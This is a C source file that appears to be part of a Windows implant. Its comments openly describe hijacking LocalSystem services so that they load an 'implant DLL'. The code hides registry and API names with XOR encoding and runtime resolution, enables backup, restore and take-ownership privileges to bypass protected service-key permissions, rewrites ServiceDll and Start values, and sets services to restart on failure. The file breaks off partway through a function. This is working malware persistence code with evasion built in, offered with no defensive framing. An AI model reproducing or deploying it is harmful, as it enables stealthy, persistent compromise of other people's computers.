#include "fivenine.h"
#include "whiterose.h"

#include <windows.h>
#include <winreg.h>
#include <shlobj.h>

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * Obfuscated registry strings (XOR 0x5A). Decoded at runtime so the service
 * hijack value names and paths never appear in clear text in the binary.
 */
static const unsigned char FVN_WIN_STR_KEY[] = {0x5A};
static const unsigned char FVN_E_SERVICE_DLL[10] = {0x09, 0x3F, 0x28, 0x2C, 0x33,
                                                    0x39, 0x3F, 0x1E, 0x36, 0x36};
static const unsigned char FVN_E_START[5] = {0x09, 0x2E, 0x3B, 0x28, 0x2E};
static const unsigned char FVN_E_SVC_NAME[7] = {0x09, 0x2C, 0x39, 0x14, 0x3B, 0x37, 0x3F};
static const unsigned char FVN_E_ORIG_DLL[7] = {0x15, 0x28, 0x33, 0x3D, 0x1E, 0x36, 0x36};
static const unsigned char FVN_E_ORIG_START[9] = {0x15, 0x28, 0x33, 0x3D, 0x09,
                                                  0x2E, 0x3B, 0x28, 0x2E};
static const unsigned char FVN_E_REG_PREFIX[33] = {
    0x09, 0x03, 0x09, 0x0E, 0x1F, 0x17, 0x06, 0x19, 0x2F, 0x28, 0x28, 0x3F,
    0x34, 0x2E, 0x19, 0x35, 0x34, 0x2E, 0x28, 0x35, 0x36, 0x09, 0x3F, 0x2E,
    0x06, 0x09, 0x3F, 0x28, 0x2C, 0x33, 0x39, 0x3F, 0x29};
static const unsigned char FVN_E_REG_SUFFIX[10] = {0x0A, 0x3B, 0x28, 0x3B, 0x37,
                                                   0x3F, 0x2E, 0x3F, 0x28, 0x29};
static const unsigned char FVN_E_BACKUP_KEY[76] = {
    0x09, 0x15, 0x1C, 0x0E, 0x0D, 0x1B, 0x08, 0x1F, 0x06, 0x17, 0x33, 0x39,
    0x28, 0x35, 0x29, 0x35, 0x3C, 0x2E, 0x06, 0x1F, 0x3E, 0x3D, 0x3F, 0x0F,
    0x2A, 0x3E, 0x3B, 0x2E, 0x3F, 0x06, 0x19, 0x36, 0x33, 0x3F, 0x34, 0x2E,
    0x29, 0x06, 0x21, 0x62, 0x1B, 0x6C, 0x63, 0x1E, 0x69, 0x6E, 0x6F, 0x77,
    0x1E, 0x6F, 0x6C, 0x6E, 0x77, 0x6E, 0x6C, 0x69, 0x19, 0x77, 0x1B, 0x1C,
    0x1C, 0x6B, 0x77, 0x1B, 0x6C, 0x63, 0x1E, 0x63, 0x1F, 0x6F, 0x69, 0x6A,
    0x1C, 0x63, 0x6C, 0x27};
static const unsigned char FVN_E_SE_BACKUP[17] = {0x09, 0x3F, 0x18, 0x3B, 0x39, 0x31, 0x2F, 0x2A,
                                                  0x0A, 0x28, 0x33, 0x2C, 0x33, 0x36, 0x3F, 0x3D,
                                                  0x3F};
static const unsigned char FVN_E_SE_RESTORE[18] = {0x09, 0x3F, 0x08, 0x3F, 0x29, 0x2E, 0x35, 0x28,
                                                   0x3F, 0x0A, 0x28, 0x33, 0x2C, 0x33, 0x36, 0x3F,
                                                   0x3D, 0x3F};
static const unsigned char FVN_E_SE_TAKE_OWNERSHIP[24] = {
    0x09, 0x3F, 0x0E, 0x3B, 0x31, 0x3F, 0x15, 0x2D, 0x34, 0x3F, 0x28, 0x29,
    0x32, 0x33, 0x2A, 0x0A, 0x28, 0x33, 0x2C, 0x33, 0x36, 0x3F, 0x3D, 0x3F};
static const unsigned char FVN_E_LOCAL_SYSTEM[11] = {0x16, 0x35, 0x39, 0x3B, 0x36, 0x09,
                                                     0x23, 0x29, 0x2E, 0x3F, 0x37};

static bool fvn_win_decode(char *out, size_t out_len, const unsigned char *encoded,
                           size_t encoded_len) {
    return wr_decode_string(out, out_len, encoded, encoded_len, FVN_WIN_STR_KEY,
                            sizeof(FVN_WIN_STR_KEY));
}

/*
 * Resolved Win32 API table (documented exception to the no-mutable-global
 * rule): resolved lazily once via GetProcAddress so the persistence and
 * privilege API names never appear in the import table. Read-only after init.
 */
typedef struct fvn_win_apis_s {
    BOOL (WINAPI *adjust_token_privileges)(
        HANDLE, BOOL, PTOKEN_PRIVILEGES, DWORD, PTOKEN_PRIVILEGES, PDWORD);
    BOOL (WINAPI *open_process_token)(
        HANDLE, DWORD, PHANDLE);
    BOOL (WINAPI *get_token_information)(
        HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD);
    BOOL (WINAPI *lookup_privilege_value_a)(
        LPCSTR, LPCSTR, PLUID);
    BOOL (WINAPI *is_user_an_admin)(
        void);
    LSTATUS (WINAPI *reg_open_key_ex_a)(
        HKEY, LPCSTR, DWORD, REGSAM, PHKEY);
    LSTATUS (WINAPI *reg_query_value_ex_a)(
        HKEY, LPCSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
    LSTATUS (WINAPI *reg_set_value_ex_a)(
        HKEY, LPCSTR, DWORD, DWORD, const BYTE *, DWORD);
    LSTATUS (WINAPI *reg_create_key_ex_a)(
        HKEY, LPCSTR, DWORD, LPSTR, DWORD, REGSAM, const LPSECURITY_ATTRIBUTES, PHKEY, LPDWORD);
    LSTATUS (WINAPI *reg_delete_key_a)(
        HKEY, LPCSTR);
    LSTATUS (WINAPI *reg_close_key)(
        HKEY);
    SC_HANDLE (WINAPI *open_sc_manager_a)(
        LPCSTR, LPCSTR, DWORD);
    BOOL (WINAPI *close_service_handle)(
        SC_HANDLE);
    BOOL (WINAPI *enum_services_status_ex_a)(
        SC_HANDLE, SC_ENUM_TYPE, DWORD, DWORD, LPBYTE, DWORD, LPDWORD, LPDWORD, LPDWORD, LPCSTR);
    SC_HANDLE (WINAPI *open_service_a)(
        SC_HANDLE, LPCSTR, DWORD);
    BOOL (WINAPI *query_service_config_a)(
        SC_HANDLE, LPQUERY_SERVICE_CONFIGA, DWORD, LPDWORD);
    BOOL (WINAPI *change_service_config2_a)(
        SC_HANDLE, DWORD, LPVOID);
    BOOL (WINAPI *start_service_a)(
        SC_HANDLE, DWORD, LPCSTR *);
    BOOL (WINAPI *control_service)(
        SC_HANDLE, DWORD, LPSERVICE_STATUS);
    BOOL (WINAPI *query_service_status)(
        SC_HANDLE, LPSERVICE_STATUS);
} fvn_win_apis_s;

static const unsigned char FVN_E_ADVAPI32[12] = {
                                                 0x3B, 0x3E, 0x2C, 0x3B, 0x2A, 0x33,
                                                 0x69, 0x68, 0x74, 0x3E, 0x36, 0x36};
static const unsigned char FVN_E_ADJUSTTOKENPRIVILEGES[21] = {
                                                              0x1B, 0x3E, 0x30, 0x2F, 0x29, 0x2E,
                                                              0x0E, 0x35, 0x31, 0x3F, 0x34, 0x0A,
                                                              0x28, 0x33, 0x2C, 0x33, 0x36, 0x3F,
                                                              0x3D, 0x3F, 0x29};
static const unsigned char FVN_E_OPENPROCESSTOKEN[16] = {
                                                         0x15, 0x2A, 0x3F, 0x34, 0x0A, 0x28,
                                                         0x35, 0x39, 0x3F, 0x29, 0x29, 0x0E,
                                                         0x35, 0x31, 0x3F, 0x34};
static const unsigned char FVN_E_GETTOKENINFORMATION[19] = {
                                                            0x1D, 0x3F, 0x2E, 0x0E, 0x35, 0x31,
                                                            0x3F, 0x34, 0x13, 0x34, 0x3C, 0x35,
                                                            0x28, 0x37, 0x3B, 0x2E, 0x33, 0x35,
                                                            0x34};
static const unsigned char FVN_E_LOOKUPPRIVILEGEVALUEA[21] = {
                                                              0x16, 0x35, 0x35, 0x31, 0x2F, 0x2A,
                                                              0x0A, 0x28, 0x33, 0x2C, 0x33, 0x36,
                                                              0x3F, 0x3D, 0x3F, 0x0C, 0x3B, 0x36,
                                                              0x2F, 0x3F, 0x1B};
static const unsigned char FVN_E_ISUSERANADMIN[13] = {
                                                      0x13, 0x29, 0x0F, 0x29, 0x3F, 0x28,
                                                      0x1B, 0x34, 0x1B, 0x3E, 0x37, 0x33,
                                                      0x34};
static const unsigned char FVN_E_REGOPENKEYEXA[13] = {
                                                      0x08, 0x3F, 0x3D, 0x15, 0x2A, 0x3F,
                                                      0x34, 0x11, 0x3F, 0x23, 0x1F, 0x22,
                                                      0x1B};
static const unsigned char FVN_E_REGQUERYVALUEEXA[16] = {
                                                         0x08, 0x3F, 0x3D, 0x0B, 0x2F, 0x3F,
                                                         0x28, 0x23, 0x0C, 0x3B, 0x36, 0x2F,
                                                         0x3F, 0x1F, 0x22, 0x1B};
static const unsigned char FVN_E_REGSETVALUEEXA[14] = {
                                                       0x08, 0x3F, 0x3D, 0x09, 0x3F, 0x2E,
                                                       0x0C, 0x3B, 0x36, 0x2F, 0x3F, 0x1F,
                                                       0x22, 0x1B};
static const unsigned char FVN_E_REGCREATEKEYEXA[15] = {
                                                        0x08, 0x3F, 0x3D, 0x19, 0x28, 0x3F,
                                                        0x3B, 0x2E, 0x3F, 0x11, 0x3F, 0x23,
                                                        0x1F, 0x22, 0x1B};
static const unsigned char FVN_E_REGDELETEKEYA[13] = {
                                                      0x08, 0x3F, 0x3D, 0x1E, 0x3F, 0x36,
                                                      0x3F, 0x2E, 0x3F, 0x11, 0x3F, 0x23,
                                                      0x1B};
static const unsigned char FVN_E_REGCLOSEKEY[11] = {
                                                    0x08, 0x3F, 0x3D, 0x19, 0x36, 0x35,
                                                    0x29, 0x3F, 0x11, 0x3F, 0x23};
static const unsigned char FVN_E_OPENSCMANAGERA[14] = {
                                                       0x15, 0x2A, 0x3F, 0x34, 0x09, 0x19,
                                                       0x17, 0x3B, 0x34, 0x3B, 0x3D, 0x3F,
                                                       0x28, 0x1B};
static const unsigned char FVN_E_CLOSESERVICEHANDLE[18] = {
                                                           0x19, 0x36, 0x35, 0x29, 0x3F, 0x09,
                                                           0x3F, 0x28, 0x2C, 0x33, 0x39, 0x3F,
                                                           0x12, 0x3B, 0x34, 0x3E, 0x36, 0x3F};
static const unsigned char FVN_E_ENUMSERVICESSTATUSEXA[21] = {
                                                              0x1F, 0x34, 0x2F, 0x37, 0x09, 0x3F,
                                                              0x28, 0x2C, 0x33, 0x39, 0x3F, 0x29,
                                                              0x09, 0x2E, 0x3B, 0x2E, 0x2F, 0x29,
                                                              0x1F, 0x22, 0x1B};
static const unsigned char FVN_E_OPENSERVICEA[12] = {
                                                     0x15, 0x2A, 0x3F, 0x34, 0x09, 0x3F,
                                                     0x28, 0x2C, 0x33, 0x39, 0x3F, 0x1B};
static const unsigned char FVN_E_QUERYSERVICECONFIGA[19] = {
                                                            0x0B, 0x2F, 0x3F, 0x28, 0x23, 0x09,
                                                            0x3F, 0x28, 0x2C, 0x33, 0x39, 0x3F,
                                                            0x19, 0x35, 0x34, 0x3C, 0x33, 0x3D,
                                                            0x1B};
static const unsigned char FVN_E_CHANGESERVICECONFIG2A[21] = {
                                                              0x19, 0x32, 0x3B, 0x34, 0x3D, 0x3F,
                                                              0x09, 0x3F, 0x28, 0x2C, 0x33, 0x39,
                                                              0x3F, 0x19, 0x35, 0x34, 0x3C, 0x33,
                                                              0x3D, 0x68, 0x1B};
static const unsigned char FVN_E_STARTSERVICEA[13] = {
                                                      0x09, 0x2E, 0x3B, 0x28, 0x2E, 0x09,
                                                      0x3F, 0x28, 0x2C, 0x33, 0x39, 0x3F,
                                                      0x1B};
static const unsigned char FVN_E_CONTROLSERVICE[14] = {
                                                       0x19, 0x35, 0x34, 0x2E, 0x28, 0x35,
                                                       0x36, 0x09, 0x3F, 0x28, 0x2C, 0x33,
                                                       0x39, 0x3F};
static const unsigned char FVN_E_QUERYSERVICESTATUS[18] = {
                                                           0x0B, 0x2F, 0x3F, 0x28, 0x23, 0x09,
                                                           0x3F, 0x28, 0x2C, 0x33, 0x39, 0x3F,
                                                           0x09, 0x2E, 0x3B, 0x2E, 0x2F, 0x29};

static void *fvn_win_resolve_named(const unsigned char *func_enc, size_t func_len) {
    char module[32];
    char func[64];
    if (!fvn_win_decode(module, sizeof(module), FVN_E_ADVAPI32, sizeof(FVN_E_ADVAPI32)) ||
        !fvn_win_decode(func, sizeof(func), func_enc, func_len)) {
        return NULL;
    }
    return wr_resolve(module, func);
}

static void fvn_win_assign(void *slot, void *fn) {
    memcpy(slot, &fn, sizeof(fn));
}

static bool fvn_win_resolve_apis(fvn_win_apis_s *apis) {
    if (apis == NULL) {
        return false;
    }
    fvn_win_assign(&apis->adjust_token_privileges,
                   fvn_win_resolve_named(FVN_E_ADJUSTTOKENPRIVILEGES,
                                         sizeof(FVN_E_ADJUSTTOKENPRIVILEGES)));
    fvn_win_assign(&apis->open_process_token,
                   fvn_win_resolve_named(FVN_E_OPENPROCESSTOKEN,
                                         sizeof(FVN_E_OPENPROCESSTOKEN)));
    fvn_win_assign(&apis->get_token_information,
                   fvn_win_resolve_named(FVN_E_GETTOKENINFORMATION,
                                         sizeof(FVN_E_GETTOKENINFORMATION)));
    fvn_win_assign(&apis->lookup_privilege_value_a,
                   fvn_win_resolve_named(FVN_E_LOOKUPPRIVILEGEVALUEA,
                                         sizeof(FVN_E_LOOKUPPRIVILEGEVALUEA)));
    fvn_win_assign(&apis->is_user_an_admin,
                   fvn_win_resolve_named(FVN_E_ISUSERANADMIN,
                                         sizeof(FVN_E_ISUSERANADMIN)));
    fvn_win_assign(&apis->reg_open_key_ex_a,
                   fvn_win_resolve_named(FVN_E_REGOPENKEYEXA,
                                         sizeof(FVN_E_REGOPENKEYEXA)));
    fvn_win_assign(&apis->reg_query_value_ex_a,
                   fvn_win_resolve_named(FVN_E_REGQUERYVALUEEXA,
                                         sizeof(FVN_E_REGQUERYVALUEEXA)));
    fvn_win_assign(&apis->reg_set_value_ex_a,
                   fvn_win_resolve_named(FVN_E_REGSETVALUEEXA,
                                         sizeof(FVN_E_REGSETVALUEEXA)));
    fvn_win_assign(&apis->reg_create_key_ex_a,
                   fvn_win_resolve_named(FVN_E_REGCREATEKEYEXA,
                                         sizeof(FVN_E_REGCREATEKEYEXA)));
    fvn_win_assign(&apis->reg_delete_key_a,
                   fvn_win_resolve_named(FVN_E_REGDELETEKEYA,
                                         sizeof(FVN_E_REGDELETEKEYA)));
    fvn_win_assign(&apis->reg_close_key,
                   fvn_win_resolve_named(FVN_E_REGCLOSEKEY,
                                         sizeof(FVN_E_REGCLOSEKEY)));
    fvn_win_assign(&apis->open_sc_manager_a,
                   fvn_win_resolve_named(FVN_E_OPENSCMANAGERA,
                                         sizeof(FVN_E_OPENSCMANAGERA)));
    fvn_win_assign(&apis->close_service_handle,
                   fvn_win_resolve_named(FVN_E_CLOSESERVICEHANDLE,
                                         sizeof(FVN_E_CLOSESERVICEHANDLE)));
    fvn_win_assign(&apis->enum_services_status_ex_a,
                   fvn_win_resolve_named(FVN_E_ENUMSERVICESSTATUSEXA,
                                         sizeof(FVN_E_ENUMSERVICESSTATUSEXA)));
    fvn_win_assign(&apis->open_service_a,
                   fvn_win_resolve_named(FVN_E_OPENSERVICEA,
                                         sizeof(FVN_E_OPENSERVICEA)));
    fvn_win_assign(&apis->query_service_config_a,
                   fvn_win_resolve_named(FVN_E_QUERYSERVICECONFIGA,
                                         sizeof(FVN_E_QUERYSERVICECONFIGA)));
    fvn_win_assign(&apis->change_service_config2_a,
                   fvn_win_resolve_named(FVN_E_CHANGESERVICECONFIG2A,
                                         sizeof(FVN_E_CHANGESERVICECONFIG2A)));
    fvn_win_assign(&apis->start_service_a,
                   fvn_win_resolve_named(FVN_E_STARTSERVICEA,
                                         sizeof(FVN_E_STARTSERVICEA)));
    fvn_win_assign(&apis->control_service,
                   fvn_win_resolve_named(FVN_E_CONTROLSERVICE,
                                         sizeof(FVN_E_CONTROLSERVICE)));
    fvn_win_assign(&apis->query_service_status,
                   fvn_win_resolve_named(FVN_E_QUERYSERVICESTATUS,
                                         sizeof(FVN_E_QUERYSERVICESTATUS)));
    return true;
}

static const fvn_win_apis_s *fvn_win_apis(void) {
    static fvn_win_apis_s apis;
    static bool resolved = false;
    if (!resolved) {
        (void)fvn_win_resolve_apis(&apis);
        resolved = true;
    }
    return &apis;
}

enum {
    FVN_REG_SUBKEY_MAX = 512,
    FVN_FAILURE_RESET_PERIOD = 86400,
    FVN_FAILURE_DELAY_MS = 5000
};


static char *fvn_win_dup_string(const char *src) {
    if (src == NULL) {
        return NULL;
    }

    const size_t len = strlen(src) + 1U;
    char *copy = (char *)malloc(len);
    if (copy == NULL) {
        return NULL;
    }
    memcpy(copy, src, len);
    return copy;
}

static bool fvn_win_copy_string(char *dst, size_t dst_len, const char *src) {
    if (dst == NULL || dst_len == 0U || src == NULL) {
        return false;
    }

    const int written = snprintf(dst, dst_len, "%s", src);
    return written >= 0 && (size_t)written < dst_len;
}

/* Enable a token privilege. Elevated tokens carry these privileges disabled by
 * default, so they must be switched on before touching TrustedInstaller-owned
 * service registry keys. */
static bool fvn_win_enable_privilege(const unsigned char *encoded, size_t len) {
    char privilege[32];
    if (!fvn_win_decode(privilege, sizeof(privilege), encoded, len)) {
        return false;
    }

    HANDLE token = NULL;
    if (!fvn_win_apis()->open_process_token(GetCurrentProcess(),
                                            TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) {
        return false;
    }

    LUID luid = {0};
    bool ok = fvn_win_apis()->lookup_privilege_value_a(NULL, privilege, &luid) != 0;
    if (ok) {
        TOKEN_PRIVILEGES tp = {0};
        tp.PrivilegeCount = 1U;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = fvn_win_apis()->adjust_token_privileges(token, FALSE, &tp, 0, NULL, NULL) != 0;
    }

    CloseHandle(token);
    return ok;
}

/* Enable every privilege required to write protected service keys. */
static void fvn_win_enable_persist_privileges(void) {
    (void)fvn_win_enable_privilege(FVN_E_SE_BACKUP, sizeof(FVN_E_SE_BACKUP));
    (void)fvn_win_enable_privilege(FVN_E_SE_RESTORE, sizeof(FVN_E_SE_RESTORE));
    (void)fvn_win_enable_privilege(FVN_E_SE_TAKE_OWNERSHIP, sizeof(FVN_E_SE_TAKE_OWNERSHIP));
}

/* Open (or create) a key with REG_OPTION_BACKUP_RESTORE, which bypasses the
 * key DACL when SeBackup/SeRestore are enabled. */
static bool fvn_win_open_backup_restore(const char *subkey, REGSAM access, HKEY *key_out) {
    if (subkey == NULL || key_out == NULL) {
        return false;
    }

    fvn_win_enable_persist_privileges();
    HKEY key = NULL;
    const LONG result = fvn_win_apis()->reg_create_key_ex_a(HKEY_LOCAL_MACHINE, subkey, 0, NULL,
                                         REG_OPTION_BACKUP_RESTORE, access, NULL, &key, NULL);
    if (result != ERROR_SUCCESS) {
        return false;
    }
    *key_out = key;
    return true;
}

/* Build the service key path (no Parameters suffix), where Start lives. */
static bool fvn_win_service_key_path(char *out, size_t out_len, const char *service) {
    if (out == NULL || out_len == 0U || service == NULL || service[0] == '\0') {
        return false;
    }

    char prefix[64] = {0};
    if (!fvn_win_decode(prefix, sizeof(prefix), FVN_E_REG_PREFIX, sizeof(FVN_E_REG_PREFIX))) {
        return false;
    }
    const int written = snprintf(out, out_len, "%s\\%s", prefix, service);
    return written >= 0 && (size_t)written < out_len;
}

static bool fvn_win_registry_path(char *out, size_t out_len, const char *service) {
    if (out == NULL || out_len == 0U || service == NULL || service[0] == '\0') {
        return false;
    }

    char prefix[64] = {0};
    char suffix[16] = {0};
    if (!fvn_win_decode(prefix, sizeof(prefix), FVN_E_REG_PREFIX, sizeof(FVN_E_REG_PREFIX)) ||
        !fvn_win_decode(suffix, sizeof(suffix), FVN_E_REG_SUFFIX, sizeof(FVN_E_REG_SUFFIX))) {
        return false;
    }
    const int written = snprintf(out, out_len, "%s\\%s\\%s", prefix, service, suffix);
    return written >= 0 && (size_t)written < out_len;
}

static bool fvn_win_reg_get_string(HKEY key, const char *value_name, char *out, size_t out_len,
                                   uint32_t *type_out) {
    if (key == NULL || value_name == NULL || out == NULL || out_len == 0U ||
        out_len > (size_t)MAXDWORD) {
        return false;
    }

    DWORD type = 0;
    DWORD size = (DWORD)out_len;
    const LONG result = fvn_win_apis()->reg_query_value_ex_a(key, value_name, NULL, &type,
                                                             (LPBYTE)out, &size);
    if (result != ERROR_SUCCESS || size == 0U || (type != REG_SZ && type != REG_EXPAND_SZ)) {
        return false;
    }

    out[out_len - 1U] = '\0';
    if (type_out != NULL) {
        *type_out = (uint32_t)type;
    }
    return out[0] != '\0';
}

static bool fvn_win_reg_set_string(HKEY key, const char *value_name, const char *value,
                                   uint32_t type) {
    if (key == NULL || value_name == NULL || value == NULL ||
        (type != FVN_REG_SZ && type != FVN_REG_EXPAND_SZ)) {
        return false;
    }

    const size_t value_len = strlen(value) + 1U;
    if (value_len > (size_t)MAXDWORD) {
        return false;
    }

    return fvn_win_apis()->reg_set_value_ex_a(key, value_name, 0, (DWORD)type, (const BYTE *)value,
                          (DWORD)value_len) == ERROR_SUCCESS;
}

static bool fvn_win_is_elevated(void) {
    HANDLE token = NULL;
    if (!fvn_win_apis()->open_process_token(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        return false;
    }

    TOKEN_ELEVATION elevation = {0};
    DWORD length = 0;
    bool elevated = false;
    if (fvn_win_apis()->get_token_information(token, TokenElevation, &elevation, sizeof(elevation),
                                     &length)) {
        /* TokenElevation is the definitive "am I elevated" signal under UAC. */
        elevated = elevation.TokenIsElevated != 0;
    } else {
        /* Without UAC (older systems), fall back to group membership. */
        elevated = fvn_win_apis()->is_user_an_admin() != 0;
    }

    CloseHandle(token);
    return elevated;
}

static void *fvn_win_scm_open(bool enumerate) {
    /* CONNECT is also required: OpenService is called during enumeration. */
    const DWORD access = enumerate ? (DWORD)(SC_MANAGER_ENUMERATE_SERVICE | SC_MANAGER_CONNECT)
                                   : (DWORD)SC_MANAGER_CONNECT;
    return (void *)fvn_win_apis()->open_sc_manager_a(NULL, NULL, access);
}

static void fvn_win_scm_close(void *scm) {
    if (scm != NULL) {
        (void)fvn_win_apis()->close_service_handle((SC_HANDLE)scm);
    }
}

static bool fvn_win_enum_services(void *scm, fvn_service_list_s *out) {
    if (scm == NULL || out == NULL) {
        return false;
    }

    const DWORD service_type = (DWORD)(SERVICE_WIN32_OWN_PROCESS | SERVICE_WIN32_SHARE_PROCESS);
    DWORD needed = 0;
    DWORD returned = 0;
    (void)fvn_win_apis()->enum_services_status_ex_a((SC_HANDLE)scm, SC_ENUM_PROCESS_INFO,
                                                    service_type, SERVICE_STATE_ALL, NULL, 0,
                                                    &needed, &returned, NULL, NULL);
    if (needed == 0U) {
        return false;
    }

    ENUM_SERVICE_STATUS_PROCESSA *services =
        (ENUM_SERVICE_STATUS_PROCESSA *)malloc((size_t)needed);
    if (services == NULL) {
        return false;
    }
    if (!fvn_win_apis()->enum_services_status_ex_a((SC_HANDLE)scm, SC_ENUM_PROCESS_INFO,
                                                   service_type, SERVICE_STATE_ALL,
                                                   (LPBYTE)services, needed, &needed, &returned,
                                                   NULL, NULL)) {
        free(services);
        return false;
    }

    char **names = (char **)calloc((size_t)returned, sizeof(char *));
    uint32_t *stopped = (uint32_t *)calloc((size_t)returned, sizeof(uint32_t));
    if (names == NULL || stopped == NULL) {
        free(names);
        free(stopped);
        free(services);
        return false;
    }

    DWORD allocated = 0U;
    for (DWORD i = 0U; i < returned; i++) {
        names[i] = fvn_win_dup_string(services[i].lpServiceName);
        if (names[i] == NULL) {
            goto cleanup;
        }
        allocated = i + 1U;
        stopped[i] = (services[i].ServiceStatusProcess.dwCurrentState == SERVICE_STOPPED)
                         ? 1U
                         : 0U;
    }
    free(services);

    out->names = names;
    out->stopped = stopped;
    out->count = (size_t)returned;
    return true;

cleanup:
    for (DWORD i = 0U; i < allocated; i++) {
        free(names[i]);
    }
    free(names);
    free(stopped);
    free(services);
    return false;
}

static bool fvn_win_query_config(void *scm, const char *name, char *binary_out,
                                 size_t binary_len, uint32_t *start_type_out) {
    if (scm == NULL || name == NULL || binary_out == NULL || binary_len == 0U ||
        start_type_out == NULL) {
        return false;
    }

    SC_HANDLE service = fvn_win_apis()->open_service_a((SC_HANDLE)scm, name, SERVICE_QUERY_CONFIG);
    if (service == NULL) {
        return false;
    }

    DWORD needed = 0;
    (void)fvn_win_apis()->query_service_config_a(service, NULL, 0, &needed);
    if (needed == 0U) {
        fvn_win_apis()->close_service_handle(service);
        return false;
    }

    QUERY_SERVICE_CONFIGA *config = (QUERY_SERVICE_CONFIGA *)malloc((size_t)needed);
    if (config == NULL) {
        fvn_win_apis()->close_service_handle(service);
        return false;
    }

    char local_system[16];
    if (!fvn_win_decode(local_system, sizeof(local_system), FVN_E_LOCAL_SYSTEM,
                        sizeof(FVN_E_LOCAL_SYSTEM))) {
        free(config);
        fvn_win_apis()->close_service_handle(service);
        return false;
    }

    bool ok = false;
    /* Only hijack LocalSystem services: the implant DLL lives in the current
     * user's LOCALAPPDATA, which LocalService/NetworkService cannot read. */
    if (fvn_win_apis()->query_service_config_a(service, config, needed, &needed) &&
        strcmp(config->lpServiceStartName, local_system) == 0 &&
        fvn_win_copy_string(binary_out, binary_len, config->lpBinaryPathName)) {
        *start_type_out = (uint32_t)config->dwStartType;
        ok = true;
    }

    free(config);
    fvn_win_apis()->close_service_handle(service);
    return ok;
}

static bool fvn_win_service_read_dll(const char *name, char *dll_out, size_t dll_len,
                                     uint32_t *type_out) {
    if (name == NULL || dll_out == NULL || dll_len == 0U) {
        return false;
    }

    char subkey[FVN_REG_SUBKEY_MAX] = {0};
    if (!fvn_win_registry_path(subkey, sizeof(subkey), name)) {
        return false;
    }

    HKEY key = NULL;
    if (fvn_win_apis()->reg_open_key_ex_a(HKEY_LOCAL_MACHINE, subkey, 0, KEY_QUERY_VALUE, &key) !=
        ERROR_SUCCESS) {
        return false;
    }

    char service_dll[16] = {0};
    if (!fvn_win_decode(service_dll, sizeof(service_dll), FVN_E_SERVICE_DLL,
                        sizeof(FVN_E_SERVICE_DLL))) {
        fvn_win_apis()->reg_close_key(key);
        return false;
    }
    const bool result = fvn_win_reg_get_string(key, service_dll, dll_out, dll_len, type_out);
    fvn_win_apis()->reg_close_key(key);
    return result;
}

static bool fvn_win_service_write_dll(const char *name, const char *dll, uint32_t type) {
    if (name == NULL || dll == NULL || dll[0] == '\0') {
        return false;
    }

    char subkey[FVN_REG_SUBKEY_MAX] = {0};
    if (!fvn_win_registry_path(subkey, sizeof(subkey), name)) {
        return false;
    }

    const size_t dll_len = strlen(dll) + 1U;
    if (dll_len > (size_t)MAXDWORD) {
        return false;
    }

    HKEY key = NULL;
    if (!fvn_win_open_backup_restore(subkey, KEY_SET_VALUE, &key)) {
        return false;
    }

    char service_dll[16] = {0};
    if (!fvn_win_decode(service_dll, sizeof(service_dll), FVN_E_SERVICE_DLL,
                        sizeof(FVN_E_SERVICE_DLL))) {
        fvn_win_apis()->reg_close_key(key);
        return false;
    }
    const LONG result =
        fvn_win_apis()->reg_set_value_ex_a(key, service_dll, 0, (DWORD)type, (const BYTE *)dll,
                                (DWORD)dll_len);
    fvn_win_apis()->reg_close_key(key);
    return result == ERROR_SUCCESS;
}

static bool fvn_win_set_start_type(void *scm, const char *name, uint32_t start_type) {
    (void)scm;
    if (name == NULL) {
        return false;
    }

    /* Write the Start DWORD directly: ChangeServiceConfigA requires a service
     * DACL grant that some protected services deny even to administrators. */
    char subkey[FVN_REG_SUBKEY_MAX] = {0};
    if (!fvn_win_service_key_path(subkey, sizeof(subkey), name)) {
        return false;
    }

    HKEY key = NULL;
    if (!fvn_win_open_backup_restore(subkey, KEY_SET_VALUE, &key)) {
        return false;
    }

    char start_name[8] = {0};
    if (!fvn_win_decode(start_name, sizeof(start_name), FVN_E_START, sizeof(FVN_E_START))) {
        fvn_win_apis()->reg_close_key(key);
        return false;
    }
    const DWORD value = (DWORD)start_type;
    const LONG result = fvn_win_apis()->reg_set_value_ex_a(key, start_name, 0, REG_DWORD,
                                                           (const BYTE *)&value,
                                                           sizeof(value));
    fvn_win_apis()->reg_close_key(key);
    return result == ERROR_SUCCESS;
}

static bool fvn_win_set_failure_restart(void *scm, const char *name, bool enable) {
    if (scm == NULL || name == NULL) {
        return false;
    }

    SC_HANDLE service = fvn_win_apis()->open_service_a((SC_HANDLE)scm, name, SERVICE_CHANGE_CONFIG);
    if (service == NULL) {
        return false;
    }

    SERVICE_FAILURE_ACTIONSA actions = {0};
    SC_ACTION action = {0};
    actions.cActions = 1U;
    actions.lpsaActions = &action;
    if (enable) {
        action.Type = SC_ACTION_RESTART;
        action.Delay = (DWORD)FVN_FAILURE_DELAY_MS;
        actions.dwResetPeriod = (DWORD)FVN_FAILURE_RESET_PERIOD;
    } else {
        action.Type = SC_ACTION_NONE;
    }

    const BOOL ok =
        fvn_win_apis()->change_service_config2_a(service, SERVICE_CONFIG_FAILURE_ACTIONS, &actions);
    fvn_win_apis()->close_service_handle(service);
    return ok != 0;
}

static bool fvn_win_start_service(void *scm, const char *name) {
    if (scm == NULL || name == NULL) {
        return false;
    }

    SC_HANDLE service = fvn_win_apis()->open_service_a((SC_HANDLE)scm, name, SERVICE_START);
    if (service == NULL) {
        return false;
    }

    bool ok = false;
    if (fvn_win_apis()->start_service_a(service, 0, NULL)) {
        ok = true;
    } else if (GetLastError() == ERROR_SERVICE_ALREADY_RUNNING) {
        ok = true;
    }

    fvn_win_apis()->close_service_handle(service);
    return ok;
}

static bool fvn_win_stop_service(void *scm, const char *name) {
    if (scm == NULL || name == NULL) {
        return false;
    }

    SC_HANDLE service = fvn_win_apis()->open_service_a((SC_HANDLE)scm, name, SERVICE_STOP);
    if (service == NULL) {
        return false;
    }

    SERVICE_STATUS status = {0};
    const BOOL ok = fvn_win_apis()->control_service(service, SERVICE_CONTROL_STOP, &status);
    fvn_win_apis()->close_service_handle(service);
    return ok != 0;
}

static bool fvn_win_query_status(void *scm, const char *name, uint32_t *state_out) {
    if (scm == NULL || name == NULL || state_out == NULL) {
        return false;
    }

